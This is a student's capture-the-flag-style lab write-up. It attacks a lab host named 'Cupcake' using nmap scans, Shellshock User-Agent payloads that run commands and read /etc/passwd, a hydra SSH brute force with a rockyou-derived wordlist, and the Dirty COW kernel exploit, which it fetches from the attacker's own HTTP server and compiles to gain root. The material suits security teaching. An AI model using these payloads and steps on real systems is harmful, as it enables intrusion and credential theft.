# Activity 4.1 - Exploiting Cupcake 

## Part 1 - Active Recon

* What can you find out about the target?

* Make sure to check the top 100 TCP ports to see what ports are listening

Port 80 is listening!

<img width="537" height="166" alt="image" src="https://github.com/user-attachments/assets/4423d3b0-6040-40f6-9e5b-5a8388446c55" />

* For those ports that are open, run another scan that attempts to run version detection against the service port.

<img width="1254" height="474" alt="image" src="https://github.com/user-attachments/assets/87fe9882-99b0-4c55-9d18-39696e8a006d" />

Apache 2.4.52

<img width="760" height="186" alt="image" src="https://github.com/user-attachments/assets/5cd20973-7b0b-48ea-a1f0-ad16883ad1f7" />


## Part 2 - Dealing with Targets and Scans

Install nmaptocsv using the following commands
```
sudo apt update
sudo apt install python3-pip
sudo pip install nmaptocsv -break-system-packages
```
* Organizing results of scan (make sure in correct directory to store)

`nmap -sT -sV -top-ports 100 -Pn 10.0.5.23 -oG top100.txt`

* check output

`cat top100.txt`

* convert to processible text

`nmaptocsv -i top100.txt -d "," `

* paste into form 

<img width="771" height="134" alt="image" src="https://github.com/user-attachments/assets/19cac8cf-f564-40d9-b26a-1b230779411d" />


## Part 3 -  Vulnerability Detection

OpenSSH 5.3 (protocol 2.0)
* Remote code execution
* Hijacking 
* [source](https://blog.qualys.com/vulnerabilities-threat-research/2024/07/01/regresshion-remote-unauthenticated-code-execution-vulnerability-in-openssh-server) 

Apache httpd 2.2.15 (CentOS)
* Denial of service
* Timeout issues
* Authentication Bypass
* [source](https://httpd.apache.org/security/vulnerabilities_22.html#:~:text=moderate:%20mod_dav%20crash%20(CVE%2D,Affects)  )

## Part 4 - Remote Code Execution Vulnerability

* testing some things

`sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /usr/bin/whoami" 10.0.5.23`

<img width="1029" height="503" alt="image" src="https://github.com/user-attachments/assets/e2a07986-8ba6-4381-a117-481b47564a07" />

* Getting the kernel version

`sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/uname -a" 10.0.5.23`

<img width="1025" height="499" alt="image" src="https://github.com/user-attachments/assets/d021f28d-c7cb-41cf-8b26-576ef16af885" />

[source](https://www.geeksforgeeks.org/linux-unix/uname-command-in-linux-with-examples/)

* shows current OS

`curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/redhat-release' bash -s :'' http://10.0.5.23/cgi-bin/status`

<img width="1007" height="84" alt="image" src="https://github.com/user-attachments/assets/7133bec0-b6c6-48c5-8a61-209f5ec19a0d" />

* show contents of /etc/passwd

`curl -H 'UserAgent: () { :; }; echo ; echo ; /bin/cat /etc/passwd' bash -s :' ' http://10.0.5.23/cgi-bin/status ` 

<img width="938" height="588" alt="image" src="https://github.com/user-attachments/assets/61653c7e-bb7e-4c83-91bd-1ffca98f41ff" />

* The code behind the status cgi

`curl http://10.0.5.23/cgi-bin/status`

<img width="616" height="138" alt="image" src="https://github.com/user-attachments/assets/8383450c-ec76-459a-aba2-6ce939fb9313" />


* The results of running ifconfig

`curl ifconfig.me/ip 10.0.5.23`

<img width="554" height="56" alt="image" src="https://github.com/user-attachments/assets/1be12c36-344c-41e5-9a6c-33f8bcf935b5" />

## Part 5 - The foothold

* Building a password list

`curl -H 'UserAgent: () { :; }; echo ; echo ; /bin/cat /etc/passwd' http://10.0.5.23/cgi-bin/status -k --output passwd.txt `

`cat passwd.txt`

<img width="1015" height="681" alt="image" src="https://github.com/user-attachments/assets/3d7b88b2-3bba-4696-b10d-331db52544d4" />

* copy rockyou file to current directory

`cp /usr/share/wordlists/rockyou.txt.gz rockyou.txt.gz `

<img width="467" height="46" alt="image" src="https://github.com/user-attachments/assets/e625cc86-751a-4023-8821-ea6c7fc64895" />

* unzip it

`gzip -d rockyou.txt.gz`

* put mentions of samwise account into a doc of possible passwords

`grep -i 'samwise' rockyou.txt > possiblesamwise.txt`

<img width="387" height="484" alt="image" src="https://github.com/user-attachments/assets/162afa20-6534-45a4-af06-06b227640470" />

* update settings to allow hyra to run 

`kali-tweaks`

Hardening -> SSH Client

<img width="770" height="288" alt="image" src="https://github.com/user-attachments/assets/35d82a6b-3989-40ee-945d-39f094b272cb" />

* brute force using hydra

`hydra -l samwise -P samwisepasswords.txt 10.0.5.23 -t 4 ssh`

<img width="766" height="187" alt="image" src="https://github.com/user-attachments/assets/8c448f6d-182e-4e50-baee-5a0f61fc01e2" />

wow that was easy and we can ssh in!

## Part 6 - Root Compromise

`searchsploit Linuz Kernel 2.6 `

* file path 40839 which showed that it was an exploit for privilege escalation

`sudo searchsploit -m 40839`

<img width="673" height="177" alt="image" src="https://github.com/user-attachments/assets/b9225f53-99d1-4b70-a713-b429c5a838cc" />

* start http server on host machine

`python -m http.server 1234`

* on ssh/cupcake connect to server and pull file

`wget http://10.0.17.31:1234/40839.c`

<img width="551" height="166" alt="image" src="https://github.com/user-attachments/assets/275c9228-fbd1-49d6-a612-0f78d25e4c55" />

* get the script ready to run

`gcc 40839.c -o meow -lpthread -lcrypt`

* execute

`./meow`

<img width="612" height="278" alt="image" src="https://github.com/user-attachments/assets/773ef6c0-45f8-4fbb-b1e6-db5e845d2987" />

* FART FIRE

<img width="347" height="123" alt="image" src="https://github.com/user-attachments/assets/edef28eb-f0b1-4dd2-83ac-cd6ee47a4488" />


## Reflection:

This lab did through some headaches my way. It didn't help there was another script that was one digit away, 40389 that I kept trying to grab instead. I should have noticed it was a php file. The syntax of the initial curl commends also drove me a bit crazy but at the end it was satisfying to break through. 

